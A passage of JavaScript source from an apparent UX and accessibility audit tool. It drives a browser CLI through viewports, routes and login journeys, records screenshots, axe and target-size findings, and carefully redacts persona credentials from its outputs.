      if (axe !== null && colorsUnsettled) measureFailed(AXE_COLOR_SKIP_CALL);
    } else {
      measureFailed('a11y');
    }

    const targetsRead = await evalJson(run, measuresNs.TARGET_SIZE_EVAL);
    const boxes = targetsRead.ok ? targetBoxes(targetsRead.value) : null;
    const targets = boxes === null ? null : targetsRead.value;
    if (boxes === null) measureFailed('eval:target-size');
    else {
      usableValue = true;
      countTargetExemptions(targetSizeExempt, boxes);
    }
    if (targets?.truncated === true || targets?.exempt_budget_exhausted === true) {
      targetSizeExempt.partial = true;
    }
    if (targets?.truncated === true) measureFailed('eval:target-size:truncated');
    const overflow = measuredValue('eval:overflow', await evalJson(run, measuresNs.OVERFLOW_EVAL));
    const errors = measuredValue('errors', readEvalPayload(await run(['errors', '--json'])));
    if (usableValue && !redirected) {
      measured = true;
      if (isRoute) measuredRoutes.add(routePath);
    }

    const measurePath = path.join(mDir, `${stem}.json`);
    fs.writeFileSync(measurePath, `${JSON.stringify({ route: routePath, viewport: vpName, title, targets, overflow, primary: actions }, null, 2)}\n`, 'utf8');

    const fullShot = path.join(shotsDir, `${screenshotName({ route: routePath, viewport: vpName, variant: 'full' })}.png`);
    const foldShot = path.join(shotsDir, `${screenshotName({ route: routePath, viewport: vpName, variant: 'fold' })}.png`);
    const capturedFull = await captureFullPage(run, viewport, fullShot);
    if (!capturedFull) measureFailed('screenshot:full');
    await run(['screenshot', foldShot]);

    const evidence = {
      ...(capturedFull ? { screenshotFull: relative(fullShot) } : {}),
      screenshotFold: relative(foldShot),
      ...(settle.ok ? { axe: relative(axePath) } : {}),
      measures: relative(measurePath),
    };
    const ctx = { route: routePath, viewport: vpName, build, evidence };
    for (const action of actions ?? []) {
      if (!action.found || !action.cut) continue;
      const finding = primaryFinding(action, ctx);
      if (finding) findings.push(finding);
    }
    if (axe !== null) {
      findings.push(...findingsFromAxe(axe, ctx)
        .filter(({ checkId }) => !colorsUnsettled || !AXE_COLOR_CHECK_IDS.includes(checkId)));
    }
    if (targets !== null) {
      findings.push(...findingsFromTargets(targets, { ...ctx, classify: measuresNs.classifyTargetSize }));
    }
    if (overflow !== null) {
      const overflowFinding = findingFromOverflow(overflow, ctx);
      if (overflowFinding) findings.push(overflowFinding);
    }
    if (titleValue !== null) {
      const titleFinding = findingFromTitle(title, titlePattern, ctx);
      if (titleFinding) findings.push(titleFinding);
    }
    if (errors !== null) findings.push(...findingsFromErrors(errors, ctx));
  };

  /** Record every route and journey of a viewport that could not be run. */
  const skipViewport = (viewport, reason, whatFor, details) => {
    for (const route of routes) {
      const scope = { kind: 'route', name: String(route?.path ?? '/'), viewport };
      skipped.push(skipEntry(whatFor(scope), reason, scope, details));
    }
    for (const journey of journeys) {
      const scope = { kind: 'journey', name: String(journey?.name ?? 'journey'), viewport };
      skipped.push(skipEntry(whatFor(scope), reason, scope, details));
      skipStates(skipped, journey, viewport, journey?.measure ?? [], { ...details, reason });
      journeyResults.push({ name: scope.name, viewport, steps: 0, result: 'skipped' });
    }
  };

  try {
    // Device widths need the app's viewport meta. Keep the first login/route
    // open independent: a journey or this preparation can load the page first.
    // Answers whether it opened the base URL just now.
    const ensureAppDocument = async () => {
      if (hasAppDocument || !isFirstOpen) return false;
      if (!commandSucceeded(await run(['open', baseUrl]))) {
        throw new CollectError('base-url-unreachable', 'cannot open base URL — is the build running?');
      }
      return true;
    };
    const reopenApp = async () => commandSucceeded(await run(['open', baseUrl]));

    for (const viewport of viewports) {
      const vpName = String(viewport?.name ?? 'viewport');
      // A failed hash target can leave us on about:blank after the first
      // login/route. Device verification and storage clearing need the app.
      if (!hasAppDocument && appOpened && (viewport.device || login)) {
        if (!commandSucceeded(await run(['open', baseUrl]))) {
          // Without the app page a sign-in could not be cleared: abort.
          if (login) {
            throw new CollectError('base-url-unreachable', 'cannot open base URL — is the build running?');
          }
          // Earlier viewports were measured; keep their results.
          skipViewport(vpName, SKIP_REASONS.ROUTE_UNREACHABLE, ({ kind, name }) => (kind === 'route'
            ? `route:${displayName(name)}|${displayName(vpName)}`
            : `journey:${displayName(name)}`));
          continue;
        }
      }
      const applied = await applyViewport(run, viewport, measuresNs, ensureAppDocument, reopenApp);
      if (!applied.ok) {
        const { reason } = applied;
        const what = `viewport:${displayName(vpName)}${reason === SKIP_REASONS.MEASURE_FAILED ? '|eval:viewport-width' : ''}`;
        skipViewport(vpName, reason, () => what, applied);
        continue;
      }
      ranViewports.push(vpName);
      viewportModes.push(viewportMode(viewport, vpName, applied.width));
      if (login) {
        // #2354: the session stayed signed in across viewports and /login redirected before fill.
        // A failed login aborts the run, so every earlier applied viewport logged in successfully.
        if (ranViewports.length > 1) {
          // BV-004: storage clears only the open page's origin (none on about:blank).
          // Revisit if a route ends off-origin and leaves the app signed in.
          for (const kind of ['local', 'session']) {
            await run(['storage', kind, 'clear']).catch(() => {});
          }
          if (!commandSucceeded(await run(['cookies', 'clear']).catch(() => null))) {
            throw new CollectError('login-failed', 'could not clear sign-in state before the next login');
          }
        }
        isFirstOpen = await runLogin({ run, login, baseUrl, envMap, resolveCredentials, isFirstOpen });
        // A credential-bearing login open reaches run() as a batch.
        if (!isFirstOpen) {
          hasAppDocument = true;
          appOpened = true;
          openAttempted = true;
        }
      }

      for (const route of routes) {
        const routePath = String(route?.path ?? '/');
        const scope = { kind: 'route', name: routePath, viewport: vpName };
        // Clear BEFORE opening so the buffer holds only THIS route's errors;
        // read AFTER the measurements so anything the measuring evals trigger is
        // still attributed to the route that produced it.
        await run(['errors', '--clear']);
        const opened = await openMeasurement(routeUrls.get(route));
        if (!commandSucceeded(opened)) {
          // Only the first measured viewport may abort: later there are results to keep.
          if (opened && isFirstOpen && ranViewports.length === 1) {
            throw new CollectError('base-url-unreachable', `cannot open route ${displayName(routePath)} — is the build running?`);
          }
          skipped.push(skipEntry(`route:${displayName(routePath)}|${displayName(vpName)}`, SKIP_REASONS.ROUTE_UNREACHABLE, scope));
          continue;
        }
        isFirstOpen = false;
        await measurePage(routePath, viewport, { ...route, url: routeUrls.get(route) }, true);
      }

      for (const journey of journeys) {
        const pending = new Map((journey?.measure ?? []).map(item => [item['after-step'], item]));
        const outcome = await runJourney({
          pending,
          measureState: item => measurePage(stateLocation(journey, item), viewport, item),
          run,
          openMeasurement,
          journey,
          viewportName: vpName,
          startUrl: journeyUrls.get(journey),
          baseUrl,
          build,
          personas,
          envMap,
          shotsDir,
          relative,
          resolveCredentials,
          waits,
        });
        skipStates(skipped, journey, vpName, pending.values(), outcome.skipped);
        findings.push(...outcome.findings);
        journeyResults.push(outcome.record);
        if (outcome.skipped) skipped.push(outcome.skipped);
        else measured = true;
      }
    }
  } finally {
    await exec(['close', '--session', session]);
  }

  findings.sort((a, b) => (a.fingerprint < b.fingerprint ? -1 : a.fingerprint > b.fingerprint ? 1 : 0));
  fs.writeFileSync(
    findingsPath(repoRoot, runId),
    findings.map((finding) => JSON.stringify(finding)).join('\n') + (findings.length > 0 ? '\n' : ''),
    'utf8',
  );

  const timestamp = now().toISOString();
  const runRecord = makeRunRecord({
    runId,
    manifestHash,
    rubricHash,
    build,
    timestamp,
    viewports: ranViewports,
    viewportModes,
    routeCoverage: routeCoverage(repoRoot, {
      declared: routes.map((route) => String(route?.path ?? '/')),
      measured: measuredRoutes,
      redirected: redirectedRoutes,
      timestamp,
    }),
    routes: [...ranRoutes],
    journeys: journeyResults,
    targetSizeExempt,
    findings,
    skipped,
  });
  // `run-record.mjs` is the ONLY writer of the ledger (its docblock says so);
  // it re-validates through `makeRunRecord` and owns the mkdir. No cycle: that
  // module imports `./paths.mjs` + `./schema.mjs` only.
  appendRunRecord(repoRoot, runRecord);

  return {
    runId, runDir, findings, runRecord, skipped, skipSummary: summarizeSkips(skipped),
    exitCode: measured ? 0 : UNMEASURED_EXIT_CODE,
    message: measured ? null : noMeasurementsMessage(skipped, redirectedRoutes),
  };
}

/** Ask the daemon for a worktree-scoped session name; fall back to the deterministic one. */
async function resolveSession(exec, repoRoot, runId) {
  const probe = await exec(['session', 'id', '--scope', 'worktree', '--prefix', 'uxgrill']);
  const raw = String(probe.stdout ?? '').trim().split('\n').pop()?.trim() ?? '';
  if (probe.code !== 0 || raw.length === 0) return sessionName(repoRoot, runId);
  const sanitized = raw.replace(/[^A-Za-z0-9._-]/g, '-');
  return sanitized.startsWith('uxgrill') ? sanitized : `uxgrill-${sanitized}`;
}

/** UI commands may emit plain text or a JSON envelope, including failure at exit 0. */
function commandSucceeded(result) {
  if (!result || result.code !== 0) return false;
  const parsed = parseEvalOutput(result.stdout);
  const value = parsed.ok ? parsed.value : null;
  return !(value && typeof value === 'object' && 'success' in value && value.success !== true);
}

/** Read journey steps in JSON mode so an unreadable reply is detectable. */
function journeyStepOutcome(result) {
  if (Object.hasOwn(PROCESS_FAILURE_MESSAGES, result?.processFailure)) return 'tool-failed';
  const parsed = parseEvalOutput(result?.stdout);
  if (parsed.value?.success === true && result.code === 0) return 'ok';
  // The CLI can report a UI failure, lose its reply, or emit a daemon error.
  // The observed success condition decides whether the journey succeeded.
  return 'ambiguous';
}

/** Keep readiness declarations narrower than the general journey UI vocabulary. */
function assertWaitStep(line, baseUrl) {
  const argv = splitStepLine(line);
  if (argv[0] !== 'wait') throw new CollectError('invalid-wait', 'wait entries must use the wait verb');
  return assertStepArgv(argv, { baseUrl });
}

/** A failed readiness command invalidates this capture, without exposing command output. */
async function runWaits(run, waits, baseUrl) {
  for (const line of waits) {
    const argv = assertWaitStep(line, baseUrl);
    try {
      if (!commandSucceeded(await run(argv))) return false;
    } catch {
      return false;
    }
  }
  return true;
}

/** Login returns the remaining first-open state; errors never carry argv or credentials. */
async function runLogin({ run, login, baseUrl, envMap, resolveCredentials, isFirstOpen }) {
  // Locally constructed, value-free errors that may cross the redaction boundary.
  let unreachableError = null;
  let refusedError = null;
  try {
    const credentials = (resolveCredentials ?? defaultResolveCredentials)(login.persona, envMap);
    for (const [index, line] of login.steps.entries()) {
      const { argv, substituted } = prepareStepArgv(line, credentials, baseUrl);
      if (argv.length === 0) continue;
      const reply = substituted ? await runSecretStep(run, argv, baseUrl) : await run(argv);
      if (typeof reply?.refused === 'string') {
        refusedError = new CollectError('login-failed', `login failed: ${reply.refused} (login-command step ${index + 1})`);
        throw refusedError;
      }
      if (!commandSucceeded(reply)) {
        if (argv[0] === 'open' && isFirstOpen) {
          unreachableError = new CollectError('base-url-unreachable', 'cannot open login — is the build running?');
          throw unreachableError;
        }
        throw new CollectError('login-failed', 'login failed');
      }
      if (argv[0] === 'open') isFirstOpen = false;
    }
    if (login.successRe && !await journeySucceeded(run, login.successRe)) {
      throw new CollectError('login-failed', 'login failed');
    }
    return isFirstOpen;
  } catch (error) {
    // Only this locally constructed, value-free error may cross the redaction
    // boundary. Resolvers/exec can throw their own secret-bearing CollectError.
    if (error !== null && (error === unreachableError || error === refusedError)) throw error;
    // Credential resolvers and browser errors can include secret-bearing text.
    throw new CollectError('login-failed', 'login failed');
  }
}

/** `get title --json` may answer a bare string or `{title: "..."}`. */
function readTitle(payload) {
  if (payload && typeof payload === 'object' && !Array.isArray(payload)) return String(payload.title ?? '');
  return String(payload ?? '');
}

/** `get url --json` may answer a bare string or `{url: "..."}`. */
function readUrl(payload) {
  if (payload && typeof payload === 'object' && !Array.isArray(payload)) return String(payload.url ?? '');
  return String(payload ?? '');
}

/**
 * Run one `eval` and read its payload.
 * @returns {Promise<{ok: true, value: unknown}|{ok: false}>} `{ok: false}` on a
 *   non-zero exit, unparseable stdout, or an envelope with `success: false`
 *   (which arrives at exit 0 — see {@link readCommandPayload}).
 */
async function evalJson(run, script) {
  return readEvalPayload(await run(['eval', String(script ?? ''), '--json']));
}

const SCREENSHOT_GEOMETRY = `({
  width: window.innerWidth, height: window.innerHeight, scale: window.devicePixelRatio,
  pageHeight: Math.max(document.documentElement.scrollHeight, document.body?.scrollHeight ?? 0)
})`;
const MAX_CAPTURE_HEIGHT = 16_384;

/** A tall device capture can wrap to the top once its bitmap exceeds Chromium's texture limit (#2035). */
async function captureFullPage(run, viewport, file) {
  const capture = async () => commandSucceeded(await run(['screenshot', file, '--full']));
  // applyViewport gives an explicit WxH priority over a device profile.
  if (!viewport.device || parseViewport(viewport.viewport)) return capture();
  const { value: original } = await evalJson(run, SCREENSHOT_GEOMETRY);
  if (!original || ![original.width, original.height, original.pageHeight, original.scale]
    .every((n) => Number.isFinite(n) && n > 0)) return false;
  if (original.pageHeight * original.scale <= MAX_CAPTURE_HEIGHT) return capture();
  if (original.pageHeight > MAX_CAPTURE_HEIGHT) return false;

  // Capture at scale 1, then ALWAYS restore the device before returning or rethrowing:
  // a throw inside `finally` would swallow the capture's own error (no-unsafe-finally).
  let captured = false;
  let captureError = null;
  try {
    const resized = await run(['set', 'viewport', String(original.width), String(original.height), '1']);
    if (commandSucceeded(resized)) {
      const { value: actual } = await evalJson(run, SCREENSHOT_GEOMETRY);
      if (actual?.scale === 1 && actual.width === original.width && actual.height === original.height
          && actual.pageHeight === original.pageHeight) captured = await capture();
    }
  } catch (err) {
    captureError = err;
  }
  const restored = await run(['set', 'device', String(viewport.device)]);
  const { value: actual } = await evalJson(run, SCREENSHOT_GEOMETRY);
  if (!commandSucceeded(restored) || actual?.scale !== original.scale
      || actual.width !== original.width || actual.height !== original.height) {
    throw new CollectError('device-restore-failed', 'could not restore device emulation after the full-page screenshot');
  }
  if (captureError) throw captureError;
  return captured;
}

/** CLI errors may echo arguments and local paths. Only report known causes or the exit code. */
function viewportFailureMessage(result) {
  if (Object.hasOwn(PROCESS_FAILURE_MESSAGES, result?.processFailure)) return PROCESS_FAILURE_MESSAGES[result.processFailure];
  const error = parseEvalOutput(result?.stdout).value?.error;
  // agent-browser 0.43: "Session name '…' is too long. Socket path would be 173 bytes (max 103)."
  const socketTooLong = /socket path would be \d+ bytes/i;
  if ([result?.stderr, error].some((text) => typeof text === 'string' && socketTooLong.test(text))) {
    return 'agent-browser socket path is too long';
  }
  if (!Number.isInteger(result?.code)) return 'agent-browser failed to apply the viewport';
  return `agent-browser exited with code ${result.code}${result.code === 0 ? ' but reported failure' : ''}`;
}

/**
 * Apply one viewport entry and VERIFY it took effect (PRD § 5 device-mismatch risk).
 *
 * The expected width comes from `expected-width`, the configured viewport size
 * or {@link DEVICE_WIDTHS} for the device name. A viewport without an expected
 * width is skipped under `device-mismatch`.
 *
 * The previous rule ("differ from the last accepted width") accepted whatever
 * the FIRST viewport measured, since there is no previous width then. That is
 * the PRD § 5 incident verbatim: an unknown device name leaves the previous
 * device in place (measured 2026-09-12), so the run would file desktop captures
 * under a `mobile` label — the exact mislabelling this verification exists to
 * prevent. A viewport that cannot be verified is worth less than no viewport.
 *
 * @returns {Promise<{ok: boolean, width: number|null, reason?: string, message?: string, expectedWidth?: number|null}>}
 *   `reason` ∈ `apply-failed` | `measure-failed` | `device-mismatch`
 */
async function applyViewport(run, viewport, measuresNs, ensureAppDocument, reopenApp) {
  const size = parseViewport(viewport?.viewport);
  let expected = Number.isFinite(Number(viewport?.['expected-width'])) ? Number(viewport['expected-width']) : null;
  let applyResult;
  if (size) {
    applyResult = await run(['set', 'viewport', String(size[0]), String(size[1])]);
    expected = expected ?? size[0];
  } else if (viewport?.device) {
    applyResult = await run(['set', 'device', String(viewport.device)]);
    expected = expected ?? DEVICE_WIDTHS[String(viewport.device)] ?? null;
  } else {
    return {
      ok: false, width: null, reason: SKIP_REASONS.DEVICE_MISMATCH,
      message: 'Set viewport: <width>x<height> or device: <name>.',
    };
  }
  if (!commandSucceeded(applyResult)) {
    return { ok: false, width: null, reason: SKIP_REASONS.APPLY_FAILED, message: viewportFailureMessage(applyResult) };
  }
  const openedNow = size ? false : await ensureAppDocument();

  let measured = await readViewportWidth(run, measuresNs);
  // #2429: without a fresh open the width is read from whatever page the previous
  // viewport ended on, or not at all. Judge the device on the app's base URL before giving up.
  if (!size && !openedNow && expected !== null && measured !== expected && await reopenApp()) {
    measured = await readViewportWidth(run, measuresNs);
  }
  if (measured === null) return { ok: false, width: null, reason: SKIP_REASONS.MEASURE_FAILED };
  return measured === expected
    ? { ok: true, width: measured }
    : {
      ok: false, width: measured, expectedWidth: expected, reason: SKIP_REASONS.DEVICE_MISMATCH,
      message: mismatchMessage(viewport, size, measured, expected),
    };
}

/** The page's viewport width ({@link VIEWPORT_WIDTH_EVAL}), or `null` when it could not be read. */
async function readViewportWidth(run, measuresNs) {
  const read = await evalJson(run, measuresNs.VIEWPORT_WIDTH_EVAL);
  if (!read.ok) return null;
  const width = Number(read.value && typeof read.value === 'object' ? read.value.innerWidth : read.value);
  return Number.isFinite(width) ? width : null;
}

/** Why the width is wrong and what the operator can do about it. */
function mismatchMessage(viewport, size, measured, expected) {
  if (expected === null) {
    return `Device "${displayName(viewport.device)}" has no known width. Set expected-width or use one of: ${Object.keys(DEVICE_WIDTHS).join(', ')}.`;
  }
  const widths = `Measured ${measured} px, expected ${expected} px.`;
  if (size) {
    return expected === size[0]
      ? `${widths} The browser did not take the size ${size.join('x')}.`
      : `${widths} Make viewport and expected-width agree.`;
  }
  // 980 px is the layout width of a page without a viewport meta tag (see DEVICE_WIDTHS);
  // the app may also just not have opened.
  const cause = measured === 980 ? ' The page probably has no viewport meta tag.' : '';
  return `${widths}${cause} Check that the app runs and sets width=device-width.`;
}

/**
 * How an applied viewport was emulated. `viewport: WxH` only resizes the window
 * and wins over a `device:` in the same entry, so such a run must not be reported
 * as that device. Measured on agent-browser 0.43.0: after an earlier device the
 * phone's user agent stays, the device pixel ratio goes back to 1.
 */
function viewportMode(viewport, name, width) {
  const sized = parseViewport(viewport.viewport) !== null;
  const device = viewport.device ? String(viewport.device) : null;
  if (!sized) return { viewport: name, mode: 'device', width, device };
  return { viewport: name, mode: 'width-only', width, ...(device ? { ignored_device: device } : {}) };
}

/**
 * Replay one journey on one viewport and return its findings.
 *
 * Credentials: resolved only when the journey names a persona, substituted into
 * step TOKENS (after splitting, so a value containing spaces stays one argv
 * entry) and never written to any artefact — the screenshots are named by step
 * INDEX and the findings carry counts only.
 *
 * `startUrl` is resolved and origin-checked by `collect()` before any browser
 * exists ({@link resolveWithinOrigin}) — this function never turns manifest text
 * into a URL, which is what let an absolute off-origin `start` receive a
 * substituted password.
 *
 * @returns {Promise<{findings: object[], skipped: object|null, record: object}>}
 */
async function runJourney({ pending, measureState, run, openMeasurement, journey, viewportName, startUrl, baseUrl, build, personas, envMap, shotsDir, relative, resolveCredentials, waits }) {
  const name = String(journey?.name ?? 'journey');
  // Raw `name` feeds the locator, the scope and the screenshot name; `label` every message (#2331).
  const label = displayName(name);
  const scope = { kind: 'journey', name, viewport: viewportName };
  const maxSteps = Number(journey?.['max-steps']);
  const steps = Array.isArray(journey?.steps) ? journey.steps : [];
  const successPattern = journey?.success;
  let successRe = null;
  if (successPattern) {
    try {
      successRe = new RegExp(String(successPattern));
    } catch (error) {
      throw new CollectError('invalid-journey-success', `journey ${label}: success is not a valid regex (${displayName(error.message)})`);
    }
  }

  let credentials = null;
  if (journey?.persona) {
    const persona = personas.find((entry) => entry?.name === journey.persona);
    if (persona) {
      credentials = (resolveCredentials ?? defaultResolveCredentials)(persona, envMap);
    }
  }

  const start = String(journey?.start ?? '/');
  let stepsRun = 0;
  const skipJourney = (skipped) => ({
    findings: [], skipped, record: { name, viewport: viewportName, steps: stepsRun, result: 'skipped' },
  });
  if (journey?.measure !== undefined) await run(['errors', '--clear']);
  const opened = await openMeasurement(startUrl);
  if (!commandSucceeded(opened)) {
    // The journey never started, so `success: false` says nothing about the
    // product — filing `journey-failed` here would read as a UX defect and, on
    // the next run, as `fixed` once the page is reachable again.
    return skipJourney(skipEntry(`journey:${label}`, SKIP_REASONS.ROUTE_UNREACHABLE, scope));
  }
  if (!await runWaits(run, waits, baseUrl)) {
    return skipJourney(skipEntry(`journey:${label}`, SKIP_REASONS.MEASURE_FAILED, scope));
  }
  // A thrown read is no match and may contain private URL text. The origin
  // check before a credential step still reads the URL independently (#2330).
  if (await journeySucceeded(run, successRe).catch(() => false)) {
    return skipJourney(skipEntry(`journey:${label}`, SKIP_REASONS.ALREADY_SATISFIED, scope, {
      message: 'The success pattern already matches the start page. Either it is too broad (use more specific text or a URL), or an earlier viewport or journey already created that state (sign-in, storage).',
    }));
  }
  let success = false;
  let stepFailed = false;
  const shots = [];

  {
    const hardCap = Number.isFinite(maxSteps) ? maxSteps + JOURNEY_STEP_OVERRUN : steps.length;
    for (const [index, line] of steps.entries()) {
      if (stepsRun >= hardCap) break;
      // Re-asserted here, not only in collect()'s pre-flight: a guard that
      // depends on its caller having run another guard is not a guard (BV-002).
      // Validate both before and after single-pass substitution. The second
      // check never includes substituted values in its diagnostics.
      const { argv, substituted } = withStepContext(`journey ${label} step ${index + 1}`, () => prepareStepArgv(line, credentials, baseUrl));
      if (argv.length === 0) continue;
      let result;
      try {
        // The batch reply is JSON already, so the item carries no `--json`.
        result = substituted ? await runSecretStep(run, argv, baseUrl) : await run([...argv, '--json']);
      } catch (error) {
        // Inspect the exception without serializing its possibly secret-bearing argv.
        result = { processFailure: processFailureKind(error) };
      }
      if (typeof result?.refused === 'string') {
        // #2330: nothing was typed. Stop here — no screenshot or success read of the foreign page.
        const what = `journey:${label}|${displayName(viewportName)}|step ${index + 1} (${argv[0]}): ${result.refused}`;
        return skipJourney(skipEntry(what, SKIP_REASONS.MEASURE_FAILED, scope));
      }
      const outcome = journeyStepOutcome(result);
      if (outcome === 'tool-failed') {
        success = await journeySucceeded(run, successRe);
        if (!success) {
          const reason = PROCESS_FAILURE_MESSAGES[result.processFailure];
          const what = `journey:${label}|${displayName(viewportName)}|step ${index + 1} (${argv[0]}): ${reason}`;
          return skipJourney(skipEntry(what, SKIP_REASONS.MEASURE_FAILED, scope));
        }
      }
      if (outcome === 'ambiguous') stepFailed = true;
      stepsRun += 1;
      const shot = path.join(shotsDir, `${screenshotName({ route: name, viewport: viewportName, variant: `step-${stepsRun}` })}.png`);
      await run(['screenshot', shot]);
      shots.push(relative(shot));
      success ||= await journeySucceeded(run, successRe);
      const item = pending.get(index + 1);
      if (item && !stepFailed && outcome === 'ok' && await pageOnBaseOrigin(run, baseUrl) === null) {
        await measureState(item);
        pending.delete(index + 1);
        await run(['errors', '--clear']);
      }
      if (success) break;
    }
  }

  return {
    record: { name, viewport: viewportName, steps: stepsRun, result: success ? 'passed' : 'failed' },
    findings: journeyFindings({
      name,
      viewport: viewportName,
      stepsRun,
      maxSteps,
      success,
      stepFailed,
      build,
      evidence: { screenshots: shots, start: redactSpans(start, personaSecretPatterns(credentials, personas, envMap)) },
    }),
    skipped: null,
  };
}

/** Match known persona values in journey evidence and redirect targets. */
function personaSecretPatterns(credentials, personas, envMap) {
  const secrets = [
    credentials?.email,
    credentials?.password,
    ...personas.flatMap((persona) => [
      envMap.get(persona?.['login-env-email']),
      envMap.get(persona?.['login-env-password']),
    ]),
  ].filter((value) => typeof value === 'string' && value.length > 0);
  return secrets.flatMap((value) => [
    value,
    JSON.stringify(value).slice(1, -1),
    encodeURIComponent(value.toWellFormed()),
  ]).map((value) => new RegExp(RegExp.escape(value)));
}

/**
 * Substitute the two credential placeholders in ONE argv token. Never logged.
 *
 * Literal, global and single-pass (#1335): a STRING replacement argument
 * expands `$&`, `` $` ``, `$'` and `$$`, which would mangle a password holding
 * them, and `replace(string, …)` hits only the first occurrence. A replacer
 * function's return value is inserted verbatim, and one pass means a value
 * that itself contains a placeholder (an email holding `${LOGIN_PASSWORD}`) is
 * never substituted a second time.
 */
function substituteCredentials(token, credentials) {
  if (!credentials) return token;
  return token.replace(/\$\{LOGIN_(EMAIL|PASSWORD)\}/g, (_, key) =>
    key === 'EMAIL' ? (credentials.email ?? '') : (credentials.password ?? ''),
  );
}

/**
 * Keep substituted credentials in one token and out of options and foreign opens.
 * @returns {{argv: string[], substituted: boolean}} `substituted` is true when a
 *   credential was put into any token — that step must travel over stdin.
 */
function prepareStepArgv(line, credentials, baseUrl) {
  // Validate the raw split, but substitute into IT, not into the first pass's
  // normalised return: WHATWG encodes `{`/`}` in a path as %7B/%7D, which would
  // hide the placeholder. The second pass normalises the substituted value.
  const raw = splitStepLine(line);
  assertStepArgv(raw, { baseUrl });
  let substituted = false;
  const argv = raw.map((token) => {
    const value = substituteCredentials(token, credentials);
    if (/\$\{LOGIN_(EMAIL|PASSWORD)\}/.test(token)) {
      if (value.startsWith('-')) {
        throw new CollectError('step-credential-option', 'credential placeholder resolves to an option — refusing step');
      }
      // Without credentials the placeholder stays literal: nothing secret to hide.
      if (credentials) substituted = true;
    }
    return value;
  });
  return { argv: assertStepArgv(argv, { baseUrl }), substituted };
}

/** Test the journey `success` pattern against the current URL and the body text. */
async function journeySucceeded(run, successRe) {
  if (!successRe) return false;
  const urlResult = await run(['get', 'url', '--json']);
  const urlRead = readCommandPayload(urlResult);
  if (urlRead.ok && successRe.test(readUrl(urlRead.value))) return true;
  const textResult = await run(['get', 'text', 'body']);
  return textResult.code === 0 && successRe.test(String(textResult.stdout ?? ''));
}
